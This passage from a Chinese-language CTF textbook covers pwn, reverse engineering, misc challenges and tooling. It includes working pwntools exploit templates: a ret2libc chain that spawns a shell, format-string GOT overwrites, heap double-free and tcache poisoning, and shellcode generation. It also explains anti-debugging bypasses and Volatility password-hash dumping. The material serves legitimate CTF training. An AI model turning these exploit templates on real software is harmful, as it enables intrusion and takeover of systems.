    elf = ELF('./vuln')
    libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
    p = process('./vuln')
    
    # 第一步：泄露libc地址
    # 利用puts/printf打印GOT表中的函数地址
    rop_pop_rdi = 0x401233
    puts_plt = elf.plt['puts']
    puts_got = elf.got['puts']
    main_addr = elf.symbols['main']
    
    payload1 = b'A' * 72
    payload1 += p64(rop_pop_rdi)
    payload1 += p64(puts_got)
    payload1 += p64(puts_plt)
    payload1 += p64(main_addr)  # 返回main再次执行
    
    p.sendline(payload1)
    puts_addr = u64(p.recv(6).ljust(8, b'\x00'))
    
    # 计算libc基地址
    libc_base = puts_addr - libc.symbols['puts']
    system_addr = libc_base + libc.symbols['system']
    bin_sh_addr = libc_base + next(libc.search(b'/bin/sh'))
    
    # 第二步：执行system("/bin/sh")
    payload2 = b'A' * 72
    payload2 += p64(rop_pop_rdi)
    payload2 += p64(bin_sh_addr)
    payload2 += p64(system_addr)
    
    p.sendline(payload2)
    p.interactive()

# 使用DynELF自动泄露
def dynelf_leak():
    elf = ELF('./vuln')
    p = process('./vuln')
    
    def leak(addr):
        # 编写泄露函数，利用程序的漏洞读取任意地址
        payload = b'A' * 72
        # ... 构造ROP链读取addr处的数据
        p.send(payload)
        data = p.recv(4)
        return data
    
    d = DynELF(leak, elf=elf)
    system_addr = d.lookup('system', 'libc')
    print(f"system: {hex(system_addr)}")
```

### 15.4.2 格式化字符串漏洞

**1. 格式化字符串原理**

```python
# 格式化字符串漏洞：用户输入被当作printf的格式化字符串
# %x - 以十六进制输出
# %s - 输出字符串
# %n - 写入已输出的字符数到指定地址
# %<n>$x - 直接访问第n个参数

# 泄露栈上数据
# 输入：%x.%x.%x.%x.%x.%x.%x.%x
# 输出：ffffd6a0.0.8048562.f7fb5000.ffffd6c8.80485b9.ffffd6a0.61616161

# 定位参数位置
def find_format_offset():
    p = process('./fmt_vuln')
    # 发送De Bruijn序列标记
    p.sendline(b'AAAA' + b'.%x' * 20)
    output = p.recv()
    # 在输出中找到41414141的位置
    # 假设在第7个位置
    return 7  # 参数偏移

# 写入任意地址
def format_write(addr, value, offset):
    """
    利用%n写入任意值到任意地址
    """
    # 构造payload
    payload = p32(addr)           # 目标地址放在栈上
    payload += b'%{}x'.format(value - 4).encode()  # 控制输出长度
    payload += f'%{offset}$n'.encode()             # 写入到偏移位置
    
    return payload

# 更精确的写入（%hn写入2字节）
def format_write_precise(addr, value, offset):
    """
    使用%hn（写入2字节）分多次写入
    比%n（写入4字节）更精确可控
    """
    addr_low = addr
    addr_mid = addr + 2
    
    value_low = value & 0xffff
    value_mid = (value >> 16) & 0xffff
    
    # 排序写入（避免负数填充）
    writes = sorted([
        (value_low, addr_low),
        (value_mid, addr_mid)
    ], key=lambda x: x[0])
    
    payload = b""
    payload += p32(writes[0][1])
    payload += p32(writes[1][1])
    
    written = len(payload)
    for i, (val, _) in enumerate(writes):
        to_write = (val - written) % 0x10000
        if to_write == 0:
            to_write = 0x10000
        payload += f'%{to_write}x%{offset + i}$hn'.encode()
        written += to_write
    
    return payload
```

**2. 格式化字符串实战模板**

```python
from pwn import *

def fmt_exploit():
    elf = ELF('./fmt_vuln')
    p = process('./fmt_vuln')
    
    # 目标：修改GOT表，将printf改为system
    # 下次调用printf时，实际调用system
    # 输入system的参数（如"sh"），就会执行system("sh")
    
    printf_got = elf.got['printf']
    system_addr = elf.symbols['system']
    
    offset = 6  # 通过测试得到的参数偏移
    
    # 分两次写入（使用%hn）
    low = system_addr & 0xffff
    high = (system_addr >> 16) & 0xffff
    
    if low > high:
        # 第一个写入高位
        payload = p32(printf_got + 2)
        payload += p32(printf_got)
        payload += f'%{high - 8}x%{offset}$hn'.encode()
        payload += f'%{low - high}x%{offset + 1}$hn'.encode()
    else:
        payload = p32(printf_got)
        payload += p32(printf_got + 2)
        payload += f'%{low - 8}x%{offset}$hn'.encode()
        payload += f'%{high - low}x%{offset + 1}$hn'.encode()
    
    p.sendline(payload)
    p.sendline(b'sh')
    p.interactive()
```

### 15.4.3 堆利用入门

**1. glibc堆管理基础**

```
堆管理数据结构：
├── chunk（内存块）
│   ├── prev_size: 前一个chunk的大小（如果前一个chunk空闲）
│   ├── size: 当前chunk大小（含头部，低3位为标志位）
│   ├── fd: 前向指针（仅空闲chunk）
│   ├── bk: 后向指针（仅空闲chunk）
│   └── 用户数据区
│
├── bins（空闲链表）
│   ├── fastbins: 小块快速分配（< 0x80字节）
│   ├── unsorted bin: 新释放的大块
│   ├── small bins: 小块（< 0x400字节）
│   └── large bins: 大块
│
└── 关键结构
    ├── arena: 分配区（主线程使用main_arena）
    ├── tcache: 线程缓存（glibc 2.26+）
    └── top chunk: 最大的空闲块
```

**2. Use-After-Free（UAF）**

```c
// UAF漏洞示例
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

struct Data {
    void (*func_ptr)();
    char buffer[64];
};

void secret_function() {
    system("/bin/sh");
}

void normal_function() {
    printf("Normal function called\n");
}

int main() {
    struct Data *p1 = malloc(sizeof(struct Data));
    p1->func_ptr = normal_function;
    
    free(p1);  // 释放p1
    
    // p1仍然可以访问（UAF）
    struct Data *p2 = malloc(sizeof(struct Data));
    // p2可能分配到p1的同一块内存
    
    // 如果攻击者控制p2的内容，就可以覆盖p1的函数指针
    strcpy(p2->buffer, "controlled data");
    p2->func_ptr = secret_function;  // 覆盖函数指针
    
    p1->func_ptr();  // 调用被覆盖的函数指针 -> 执行secret_function
    
    return 0;
}
```

**3. Double Free**

```python
# Double Free漏洞利用
from pwn import *

def double_free_exploit():
    p = process('./heap_vuln')
    
    # 概念演示（实际利用需要根据具体题目调整）
    # 1. 分配chunk A
    allocate(p, 0, 0x60, b'A' * 0x60)
    # 2. 释放A
    free(p, 0)
    # 3. 再次释放A（Double Free）
    free(p, 0)
    # 4. 此时fastbin中: A -> A -> ...
    
    # 5. 分配新chunk，会从fastbin取出A
    allocate(p, 1, 0x60, p64(free_got))  # 将A的fd指向free@GOT
    # 6. 再次分配，从A取出
    allocate(p, 2, 0x60, b'B')
    # 7. 第三次分配，从GOT表位置取出
    allocate(p, 3, 0x60, b'C')
    # 8. 现在有一个chunk在GOT表位置
    # 可以修改free@GOT为system
    edit(p, 3, p64(system_addr))
    
    # 9. 调用free时，实际调用system
    # 如果free的参数是"/bin/sh"，就能getshell
    
    p.interactive()
```

**4. Tcache利用（glibc 2.26+）**

```python
# Tcache（Thread Local Cache）是glibc 2.26引入的优化
# 特点：不检查double free，简化了利用

# Tcache Poisoning
def tcache_poisoning():
    """
    tcache的fd指针没有像fastbin那样的检查
    可以直接将fd指向任意地址
    """
    # 1. 分配两个相同大小的chunk
    malloc(0x20)  # chunk A
    malloc(0x20)  # chunk B
    
    # 2. 释放两个chunk（进入tcache）
    free(0)  # A -> tcache
    free(1)  # B -> A -> tcache
    
    # 3. 修改A的fd指针（通过UAF或其他漏洞）
    # A的fd = target_address
    # tcache链: B -> A -> target_address
    
    # 4. 分配两个chunk后，第三次分配会到target_address
    malloc(0x20)  # 取出B
    malloc(0x20)  # 取出A
    malloc(0x20)  # 在target_address处分配！
    
    # 5. 现在可以写入target_address
```

**5. 堆利用实战建议**

```
调试工具：
- pwndbg: GDB插件，提供堆可视化
- heap: pwndbg中查看堆布局
- bins: 查看各bin的状态
- vis_heap_chunks: 可视化堆块

常用命令：
- heap -v: 查看所有堆块详情
- bins: 查看fastbins、tcache、unsorted bin等
- find_fake_fast <addr>: 寻找合适的fake chunk
- vmmap: 查看内存映射

分析步骤：
1. 确定glibc版本（影响利用策略）
2. 分析程序的功能和漏洞类型
3. 确定利用目标（GOT覆盖、__malloc_hook、__free_hook等）
4. 构造堆布局（Heap Feng Shui）
5. 编写exp并调试
```

---

## 15.5 Reverse类题型——逆向分析基础、IDA Pro入门

逆向工程是CTF中考验程序理解能力的方向，需要对汇编语言、编译原理和程序结构有深入理解。

### 15.5.1 逆向分析基础

**1. x86/x64汇编基础**

```nasm
; 常用寄存器
; 32位：EAX, EBX, ECX, EDX, ESI, EDI, ESP, EBP, EIP
; 64位：RAX, RBX, RCX, RDX, RSI, RDI, RSP, RBP, RIP, R8-R15

; 常用指令
mov eax, ebx        ; 数据传送
push eax             ; 压栈
pop ebx              ; 出栈
add eax, ebx         ; 加法
sub eax, ebx         ; 减法
xor eax, ebx         ; 异或
cmp eax, ebx         ; 比较
je label             ; 相等跳转
jne label            ; 不等跳转
jmp label            ; 无条件跳转
call function        ; 调用函数
ret                  ; 返回
lea eax, [ebx+4]    ; 加载有效地址

; 函数调用约定
; cdecl (C语言默认): 参数从右到左压栈，调用者清理栈
; stdcall (Windows API): 参数从右到左压栈，被调用者清理栈
; fastcall: 前两个参数用ECX/EDX传递
; x64 (Linux): RDI, RSI, RDX, RCX, R8, R9
; x64 (Windows): RCX, RDX, R8, R9

; 典型函数序言和结尾
push ebp             ; 保存旧的帧指针
mov ebp, esp         ; 建立新的帧指针
sub esp, 0x20        ; 为局部变量分配空间
; ... 函数体 ...
mov esp, ebp         ; 恢复栈指针
pop ebp              ; 恢复帧指针
ret                  ; 返回
```

**2. 识别常见程序结构**

```nasm
; if-else结构
cmp eax, 0
je else_branch
; then分支
jmp end_if
else_branch:
; else分支
end_if:

; for循环
mov ecx, 0           ; 初始化计数器
loop_start:
cmp ecx, 10          ; 比较
jge loop_end         ; 条件不满足则退出
; 循环体
inc ecx              ; 递增
jmp loop_start
loop_end:

; switch结构（跳转表）
cmp eax, 3
ja default_case
jmp [table + eax * 4]  ; 跳转表
```

### 15.5.2 IDA Pro入门

**1. IDA Pro基本操作**

```
IDA Pro界面组成：
├── IDA View-A: 反汇编视图（主要工作区）
│   ├── Text View: 文本模式显示汇编代码
│   └── Graph View: 图形模式显示控制流图（CFG）
│
├── Hex View: 十六进制视图
├── Strings: 字符串窗口（Shift+F12）
├── Functions: 函数列表窗口
├── Structures: 结构体窗口
├── Enums: 枚举窗口
└── Output: 输出窗口

常用快捷键：
Space:        切换文本/图形视图
F5:           反编译（生成伪代码，需要Hex-Rays插件）
N:            重命名变量/函数
X:            查看交叉引用
G:            跳转到地址
ESC:          返回上一个位置
Enter:        跟进函数/地址
Y:            修改变量类型
;:            添加注释
Ctrl+F:       搜索

函数分析技巧：
1. 先看Strings窗口，找关键字符串
2. 通过交叉引用定位关键函数
3. F5反编译，阅读伪代码
4. 分析输入处理逻辑
5. 还原算法或找flag
```

**2. IDA Python脚本**

```python
# IDA Python常用API
import idaapi
import idc
import idautils

# 获取当前地址
ea = idc.here()

# 获取函数名
func_name = idc.get_func_name(ea)

# 获取交叉引用
for xref in idautils.XrefsTo(ea):
    print(f"From: {hex(xref.frm)}")

# 遍历函数中的指令
func = idaapi.get_func(ea)
for head in idautils.Heads(func.start_ea, func.end_ea):
    print(f"{hex(head)}: {idc.GetDisasm(head)}")

# 修改字节
idc.patch_byte(addr, value)
idc.patch_word(addr, value)
idc.patch_dword(addr, value)

# 读取数据
byte_val = idc.get_wide_byte(addr)
word_val = idc.get_wide_word(addr)
dword_val = idc.get_wide_dword(addr)

# 设置数据类型
idc.SetType(addr, "int __fastcall(int a1, int a2)")

# 批量重命名
for i in range(10):
    idc.set_name(addr + i * 4, f"array_{i}", idc.SN_CHECK)
```

### 15.5.3 常见逆向题型与技巧

**1. 算法识别**

```python
# 常见加密算法的识别特征

# AES
# - 有S-Box（0x63, 0x7C, 0x77, 0x7B, 0xF2...）
# - 有MixColumns和ShiftRows操作
# - 通常有10/12/14轮

# RC4
# - 有256字节的S数组初始化（0-255交换）
# - KSA (Key Scheduling Algorithm) 和 PRGA (Pseudo-Random Generation Algorithm)

# Base64
# - "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
# - 每3字节编码为4字符

# TEA/XTEA
# - 常数 0x9E3779B9（黄金比例）
# - 32轮循环

# CRC32
# - 多项式 0xEDB88320
# - 256项查找表
```

**2. 反调试技术识别**

```python
# 常见反调试技术
# 1. IsDebuggerPresent()
# 检查PEB->BeingDebugged字段
call IsDebuggerPresent
test eax, eax
jnz debugger_detected

# 2. 时间检测
rdtsc  ; 读取时间戳
; ... 执行代码 ...
rdtsc
; 比较两次时间差，如果过大则说明被调试

# 3. INT 2D
int 2dh  ; 调试器检测

# 4. NtQueryInformationProcess
; 检查ProcessDebugPort (0x7)
; 检查ProcessDebugObjectHandle (0x1E)

# 5. 异常处理
; 设置自定义SEH，故意触发异常
; 调试器可能先捕获异常，改变程序流程

# 绕过方法：
# 1. 修改PEB: byte ptr ds:[eax+2], 0
# 2. 使用ScyllaHide等插件
# 3. 动态patch关键检测指令
```

**3. 常用逆向工具**

| 工具 | 用途 | 特点 |
|------|------|------|
| IDA Pro | 反汇编/反编译 | 最强大的静态分析工具 |
| Ghidra | 反汇编/反编译 | NSA开源，免费 |
| x64dbg/x32dbg | 动态调试 | Windows调试器 |
| GDB + pwndbg | 动态调试 | Linux调试器 |
| radare2/rizin | 反汇编/调试 | 开源命令行工具 |
| Binary Ninja | 反汇编/反编译 | 界面友好 |
| Cutter | 反汇编/调试 | rizin的GUI版本 |
| dnSpy | .NET反编译 | C#程序分析 |
| JADX | Android反编译 | APK分析 |
| JEB | Android/iOS分析 | 商业级移动安全分析 |

### 15.5.4 .NET和Android逆向

```csharp
// .NET程序分析
// 使用dnSpy进行反编译和调试
// .NET程序可以直接反编译为接近源码的C#代码

// 混淆的.NET程序处理：
// 1. 使用de4dot去混淆
// de4dot.exe obfuscated.exe -o clean.exe
// 2. 常见混淆器：
// - ConfuserEx
// - .NET Reactor
// - SmartAssembly

// Android APK分析
// 1. 反编译APK
// jadx-gui app.apk           // 反编译为Java源码
// apktool d app.apk          // 反编译资源和smali
// dex2jar app.apk            // 转换为jar

// 2. Smali代码分析
// Smali是Dalvik字节码的可读形式
// invoke-virtual: 调用虚方法
// invoke-static: 调用静态方法
// const-string: 字符串常量
// if-eqz: 条件跳转

// 3. 动态调试
// 使用Frida Hook关键函数
// frida -U -f com.target.app -l hook.js
```

---

## 15.6 Misc类题型——隐写、流量分析、编码解码

Misc（杂项）是CTF中范围最广的方向，涵盖隐写术、流量分析、取证分析、编码解码等多种题型。

### 15.6.1 隐写术（Steganography）

**1. 图片隐写**

```bash
# 常用隐写分析工具
# Stegsolve: 图片通道分析
# zsteg: PNG/BMP隐写检测
# steghide: JPEG/BMP隐写提取
# exiftool: 元数据查看
# binwalk: 文件分离
# foremost: 文件恢复

# 基本分析流程
# 1. 查看文件信息
file image.png
exiftool image.png

# 2. 检查文件尾部是否有附加数据
xxd image.png | tail -20
# 或者使用010 Editor查看

# 3. 使用binwalk分离嵌入文件
binwalk -e image.png
foremost image.png

# 4. LSB隐写检测
# 使用Stegsolve查看各通道的LSB平面
# 或使用zsteg自动检测
zsteg image.png
zsteg -a image.png  # 尝试所有方法

# 5. 使用steghide提取（需要密码或空密码）
steghide extract -sf image.jpg
steghide extract -sf image.jpg -p ""

# 6. 盲水印提取
# 使用BlindWaterMark工具
python bwm.py decode hui.png hui_with_wm.png wm.png
```

**2. 音频隐写**

```bash
# 频谱图分析
# 使用Audacity或Sonic Visualiser查看频谱图
# 有时flag会以图形形式隐藏在频谱中

# SSTV（慢扫描电视）
# 使用QSSTV解码
qsstv  # 接收SSTV信号

# DTMF拨号音
# 使用multimon-ng解码
multimon-ng -t wav -a DTMF audio.wav

# 波形隐写
# 使用Audacity查看波形，观察异常

# MP3Stego
# MP3隐写工具
decode -X -P "password" stego.mp3
```

**3. 文本隐写**

```python
# 零宽字符隐写
# 使用零宽字符（如\u200b, \200c, \u200d, \ufeff）编码信息
import re

def extract_zero_width(text):
    # 提取零宽字符
    zero_width_chars = {
        '\u200b': '0',  # zero width space
        '\u200c': '1',  # zero width non-joiner
        '\u200d': '2',  # zero width joiner
        '\ufeff': '3',  # zero width no-break space
    }
    result = ""
    for c in text:
        if c in zero_width_chars:
            result += zero_width_chars[c]
    return result

# Unicode隐写
# 利用Unicode的视觉相似字符
# 例如：а(Cyrillic) vs a(Latin), ο(Greek) vs o(Latin)

# 行首空格隐写
# Tab = 1, Space = 0，组成二进制数据
```

### 15.6.2 流量分析

**1. Wireshark基础**

```
Wireshark过滤器语法：
# 显示过滤器（最常用）
ip.addr == 192.168.1.1       # IP地址过滤
tcp.port == 80               # TCP端口过滤
http.request.method == GET   # HTTP GET请求
dns.qry.name contains "flag" # DNS查询包含"flag"
tcp.stream eq 5              # 第5个TCP流
frame contains "flag"        # 帧内容包含"flag"

# 协议过滤
http                        # 只看HTTP
ftp                         # 只看FTP
dns                         # 只看DNS
smtp                        # 只看SMTP
icmp                        # 只看ICMP
usb                         # 只看USB
bluetooth                   # 只看蓝牙

# 组合过滤
http && ip.addr == 10.0.0.1
tcp.port == 80 && http.request
dns && !icmp
```

**2. 常见流量分析技巧**

```bash
# 1. HTTP流量提取文件
# 在Wireshark中：File -> Export Objects -> HTTP
# 或使用tshark命令行
tshark -r capture.pcap --export-objects http,export_dir

# 2. FTP流量分析
# FTP数据明文传输，可以直接看到文件内容
tshark -r capture.pcap -Y "ftp-data" -T fields -e data

# 3. DNS隧道检测
# DNS请求中携带大量数据，可能是DNS隧道
# 查看DNS查询的子域名部分
tshark -r capture.pcap -Y "dns" -T fields -e dns.qry.name

# 4. ICMP隧道
# 利用ICMP数据部分传输信息
tshark -r capture.pcap -Y "icmp" -T fields -e data

# 5. USB流量分析
# USB键盘流量可以还原按键
# USB鼠标流量可以还原鼠标轨迹
tshark -r usb.pcap -Y "usb.transfer_type==0x01" -T fields -e usb.capdata

# 6. 蓝牙流量
# 使用Wireshark分析蓝牙通信
```

**3. USB键盘流量还原**

```python
# USB键盘流量还原脚本
import pyshark

# HID键码映射表
KEY_MAP = {
    0x04: 'a', 0x05: 'b', 0x06: 'c', 0x07: 'd',
    0x08: 'e', 0x09: 'f', 0x0A: 'g', 0x0B: 'h',
    0x0C: 'i', 0x0D: 'j', 0x0E: 'k', 0x0F: 'l',
    0x10: 'm', 0x11: 'n', 0x12: 'o', 0x13: 'p',
    0x14: 'q', 0x15: 'r', 0x16: 's', 0x17: 't',
    0x18: 'u', 0x19: 'v', 0x1A: 'w', 0x1B: 'x',
    0x1C: 'y', 0x1D: 'z', 0x1E: '1', 0x1F: '2',
    0x20: '3', 0x21: '4', 0x22: '5', 0x23: '6',
    0x24: '7', 0x25: '8', 0x26: '9', 0x27: '0',
    0x28: '\n', 0x29: 'ESC', 0x2A: 'BACKSPACE',
    0x2C: ' ', 0x2D: '-', 0x2E: '=', 0x2F: '[',
    0x30: ']', 0x31: '\\', 0x33: ';', 0x34: "'",
    0x35: '`', 0x36: ',', 0x37: '.', 0x38: '/',
}

SHIFT_MAP = {
    0x04: 'A', 0x05: 'B', 0x06: 'C', 0x07: 'D',
    0x08: 'E', 0x09: 'F', 0x0A: 'G', 0x0B: 'H',
    0x0C: 'I', 0x0D: 'J', 0x0E: 'K', 0x0F: 'L',
    0x10: 'M', 0x11: 'N', 0x12: 'O', 0x13: 'P',
    0x14: 'Q', 0x15: 'R', 0x16: 'S', 0x17: 'T',
    0x18: 'U', 0x19: 'V', 0x1A: 'W', 0x1B: 'X',
    0x1C: 'Y', 0x1D: 'Z', 0x1E: '!', 0x1F: '@',
    0x20: '#', 0x21: '$', 0x22: '%', 0x23: '^',
    0x24: '&', 0x25: '*', 0x26: '(', 0x27: ')',
}

def decode_usb_keyboard(pcap_file):
    cap = pyshark.FileCapture(pcap_file, display_filter='usb.transfer_type==0x01')
    result = []
    
    for packet in cap:
        try:
            data = packet.usb_capdata.binary_value
            if len(data) < 3:
                continue
            
            modifiers = data[0]
            keycode = data[2]
            
            if keycode == 0:
                continue
            
            shift = modifiers & 0x22  # Left/Right Shift
            
            if keycode == 0x2A:  # Backspace
                if result:
                    result.pop()
            elif keycode in KEY_MAP:
                if shift:
                    result.append(SHIFT_MAP.get(keycode, KEY_MAP[keycode]))
                else:
                    result.append(KEY_MAP[keycode])
        except:
            continue
    
    return ''.join(result)

# 使用
text = decode_usb_keyboard('usb_traffic.pcap')
print(f"Restored text: {text}")
```

### 15.6.3 编码解码

```python
import base64
import binascii

# 1. Base编码系列
# Base64
encoded = base64.b64encode(b"flag{hello}")
decoded = base64.b64decode(encoded)

# Base32
encoded = base64.b32encode(b"flag{hello}")
decoded = base64.b32decode(encoded)

# Base16 (Hex)
encoded = base64.b16encode(b"flag{hello}")
decoded = base64.b16decode(encoded)

# Base85
encoded = base64.b85encode(b"flag{hello}")
decoded = base64.b85decode(encoded)

# Base58 (Bitcoin地址编码)
# 没有标准库，需要手动实现或使用第三方库

# 2. 十六进制编码
hex_str = binascii.hexlify(b"flag{hello}")
plain = binascii.unhexlify(hex_str)

# 3. URL编码
import urllib.parse
encoded = urllib.parse.quote("flag{hello}")
decoded = urllib.parse.unquote(encoded)

# 4. HTML实体编码
import html
encoded = html.escape("<script>alert(1)</script>")
decoded = html.unescape(encoded)

# 5. 摩尔斯电码
MORSE_CODE = {
    '.-': 'A', '-...': 'B', '-.-.': 'C', '-..': 'D', '.': 'E',
    '..-.': 'F', '--.': 'G', '....': 'H', '..': 'I', '.---': 'J',
    '-.-': 'K', '.-..': 'L', '--': 'M', '-.': 'N', '---': 'O',
    '.--.': 'P', '--.-': 'Q', '.-.': 'R', '...': 'S', '-': 'T',
    '..-': 'U', '...-': 'V', '.--': 'W', '-..-': 'X', '-.--': 'Y',
    '--..': 'Z', '-----': '0', '.----': '1', '..---': '2',
    '...--': '3', '....-': '4', '.....': '5', '-....': '6',
    '--...': '7', '---..': '8', '----.': '9'
}

def morse_decode(morse_str):
    words = morse_str.split(' / ')
    result = []
    for word in words:
        letters = word.split(' ')
        decoded_word = ''.join(MORSE_CODE.get(l, '?') for l in letters)
        result.append(decoded_word)
    return ' '.join(result)

# 6. 培根密码
def bacon_decode(text):
    text = text.upper().replace('A', '0').replace('B', '1')
    result = ""
    for i in range(0, len(text), 5):
        chunk = text[i:i+5]
        if len(chunk) == 5:
            idx = int(chunk, 2)
            result += chr(idx + ord('A'))
    return result

# 7. 各种进制转换
# 二进制转文本
binary = "01100110011011000110000101100111"
text = ''.join(chr(int(binary[i:i+8], 2)) for i in range(0, len(binary), 8))

# 八进制转文本
octal = "146 154 141 147"
text = ''.join(chr(int(o, 8)) for o in octal.split())
```

### 15.6.4 取证分析

```bash
# 1. 磁盘取证
# 使用Autopsy或FTK分析磁盘镜像
# 恢复已删除文件

# 2. 内存取证
# 使用Volatility分析内存转储
# 查看进程列表
volatility -f memory.dmp --profile=Win7SP1x64 pslist

# 查看命令行历史
volatility -f memory.dmp --profile=Win7SP1x64 cmdscan

# 导出文件
volatility -f memory.dmp --profile=Win7SP1x64 filescan
volatility -f memory.dmp --profile=Win7SP1x64 dumpfiles -Q <offset> -D output/

# 提取密码哈希
volatility -f memory.dmp --profile=Win7SP1x64 hashdump

# 查看网络连接
volatility -f memory.dmp --profile=Win7SP1x64 netscan

# 3. 文件格式分析
# 使用010 Editor分析文件结构
# 检查文件头是否正确
# 检查CRC校验
# 检查文件尾部是否有附加数据

# 常见文件头
# JPEG: FF D8 FF
# PNG: 89 50 4E 47
# GIF: 47 49 46 38
# ZIP: 50 4B 03 04
# RAR: 52 61 72 21
# PDF: 25 50 44 46
```

---

## 15.7 竞赛工具链——pwntools、z3、CyberChef、gdb/pwndbg

### 15.7.1 pwntools——二进制漏洞利用框架

pwntools是CTF中最重要的Python库，用于快速编写exploit脚本。

```python
from pwn import *

# 1. 基础设置
context.arch = 'amd64'      # 设置架构
context.os = 'linux'        # 设置操作系统
context.log_level = 'debug' # 设置日志级别

# 2. 连接目标
# 本地进程
p = process('./vuln')
# 远程服务器
p = remote('challenge.ctf.com', 10001)
# SSH连接
s = ssh('user', 'challenge.ctf.com', password='pass')

# 3. 数据打包/解包
p32(0xdeadbeef)       # 32位小端打包
p64(0xdeadbeefbeef)   # 64位小端打包
u32(b'\xef\xbe\xad\xde')  # 32位小端解包
u64(b'\xef\xbe\xad\xde\xef\xbe\xad\xde')  # 64位小端解包

# 4. 交互函数
p.send(b'data')           # 发送原始数据
p.sendline(b'data')       # 发送数据并附加换行
p.sendafter(b'>> ', b'data')  # 等待提示后发送
p.sendlineafter(b'>> ', b'data')
data = p.recv(1024)       # 接收指定字节
data = p.recvline()       # 接收一行
data = p.recvuntil(b'OK') # 接直到匹配

# 5. Shellcode生成
shellcode = asm(shellcraft.sh())          # 生成shellcode
shellcode = asm(shellcraft.execve('/bin/sh'))

# 6. ROP链构建
elf = ELF('./vuln')
rop = ROP(elf)
rop.call('system', [next(elf.search(b'/bin/sh'))])
print(rop.dump())
payload = flat(b'A' * offset, rop.chain())

# 7. Cyclic（De Bruijn序列）
cyclic(100)                    # 生成100字节的cyclic序列
cyclic_find(0x6161616c)       # 查找偏移
cyclic_find('laaa')            # 字符串形式查找

# 8. 格式化字符串自动化
fmt = FmtStr(execute_fmt=send_fmt)
fmt.write(got_addr, system_addr)
fmt.execute_writes()

# 9. DynELF自动泄露
def leak(addr):
    # 编写泄露函数
    payload = flat(b'A' * offset, pop_rdi, addr, puts_plt, main_addr)
    p.sendline(payload)
    return p.recv(4)

d = DynELF(leak, elf=elf)
system = d.lookup('system', 'libc')

# 10. 完整exploit模板
#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

elf = ELF('./challenge')
libc = ELF('./libc.so.6')

def exploit():
    p = remote('host', port) if args.REMOTE else process('./challenge')
    
    # Stage 1: Leak libc address
    # ...
    
    # Stage 2: Get shell
    # ...
    
    p.interactive()

if __name__ == '__main__':
    exploit()
```

### 15.7.2 Z3——约束求解器

Z3是微软开发的SMT求解器，常用于CTF中求解约束条件、逆向算法。

```python
from z3 import *

# 1. 基本用法
def basic_z3():
    # 创建求解器
    s = Solver()
    
    # 声明变量
    x = BitVec('x', 32)  # 32位变量
    y = BitVec('y', 32)
    
    # 添加约束
    s.add(x + y == 100)
    s.add(x - y == 20)
    
    # 检查可满足性
    if s.check() == sat:
        m = s.model()
        print(f"x = {m[x]}")
        print(f"y = {m[y]}")

# 2. 求解CTF逆向题
def solve_reverse():
    # 假设逆向分析得到以下算法
    # 输入是一串字符，经过变换后与目标值比较
    
    s = Solver()
    
    # 声明输入字符
    flag = [BitVec(f'flag_{i}', 8) for i in range(32)]
    
    # 限制字符范围（可打印ASCII）
    for c in flag:
        s.add(c >= 0x20, c <= 0x7e)
    
    # flag格式约束
    s.add(flag[0] == ord('f'))
    s.add(flag[1] == ord('l'))
    s.add(flag[2] == ord('a'))
    s.add(flag[3] == ord('g'))
    s.add(flag[4] == ord('{'))
    s.add(flag[31] == ord('}'))
    
    # 添加算法约束（根据逆向分析结果）
    # 示例：每个字符异或0x37后与目标比较
    target = [0x55, 0x52, 0x57, 0x55, 0x09, ...]  # 目标值
    for i in range(32):
        s.add(flag[i] ^ 0x37 == target[i])
    
    if s.check() == sat:
        m = s.model()
        result = ''.join(chr(m[flag[i]].as_long()) for i in range(32))
        print(f"Flag: {result}")

# 3. 求解密码学题目
def solve_crypto():
    # 求解简单方程组
    s = Solver()
    
    # RSA: c = m^e mod n
    # 如果e较小，可以用Z3求解
    c = 12345678
    e = 3
    n = 999999999
    
    m = BitVec('m', 2048)
    s.add(Pow(m, e) % n == c)
    s.add(m > 0)
    
    if s.check() == sat:
        print(f"m = {s.model()[m]}")

# 4. 求解迷宫题
def solve_maze():
    s = Solver()
    
    # 假设迷宫为10x10网格
    # 求从(0,0)到(9,9)的路径
    
    path = [Int(f'step_{i}') for i in range(20)]
    
    # 起点
    x, y = 0, 0
    
    for i in range(20):
        # 方向：0=上, 1=右, 2=下, 3=左
        s.add(path[i] >= 0, path[i] <= 3)
    
    # 根据迷宫添加约束...
    # （具体取决于迷宫布局）
```

### 15.7.3 CyberChef——编码解码瑞士军刀

CyberChef是一个强大的Web端数据编解码和分析工具。

```
CyberChef使用场景：
1. 编码转换：Base64, Hex, URL编码等
2. 数据压缩/解压：Gzip, Zlib, Brotli
3. 加解密：AES, DES, RSA等
4. 数据提取：正则匹配, JSON解析
5. 哈希计算：MD5, SHA系列
6. 进制转换：二进制, 八进制, 十六进制
7. 文本处理：去重, 排序, 统计

常见工作流：
1. Hex -> From Hex -> Gunzip -> From Base64
2. Magic (自动检测编码)
3. XOR Brute Force (单字节XOR爆破)
4. Entropy (熵分析)

本地部署：
docker run -d -p 8000:8000 mpepping/cyberchef

或直接使用在线版本：
https://gchq.github.io/CyberChef/
```

### 15.7.4 GDB/pwndbg——调试利器

```bash
# pwndbg安装
git clone https://github.com/pwndbg/pwndbg
cd pwndbg
./setup.sh

# 常用命令
gdb ./binary                  # 启动调试
b main                        # 在main函数下断点
b *0x401234                   # 在地址下断点
r                             # 运行程序
r arg1 arg2                   # 带参数运行
c                             # 继续执行
si                            # 单步执行（步入）
ni                            # 单步执行（步过）
x/20gx $rsp                  # 查看栈内容
x/s 0x401234                 # 查看字符串
telescope $rsp 20            # 递归显示栈内容（pwndbg特有）
vmmap                         # 查看内存映射
heap                          # 查看堆布局
bins                          # 查看空闲链表
vis_heap_chunks              # 可视化堆块
context                       # 显示上下文（寄存器、栈、代码）

# 条件断点
b *0x401234 if $rax == 0x42

# 监视点
watch *0x601050              # 监视地址变化

# 寄存器操作
set $rax = 0x42              # 修改寄存器值

# 内存修改
set {int}0x601050 = 0x42     # 修改内存值
```

### 15.7.5 其他常用工具

```bash
# 1. ROPgadget - 查找ROP gadgets
ROPgadget --binary ./vuln --only "pop|ret"
ROPgadget --binary ./vuln --ropchain

# 2. one_gadget - 查找execve("/bin/sh") gadget
one_gadget libc.so.6

# 3. ropper - 另一个ROP gadget查找工具
ropper -f ./vuln --search "pop rdi"

# 4. checksec - 查看二进制保护措施
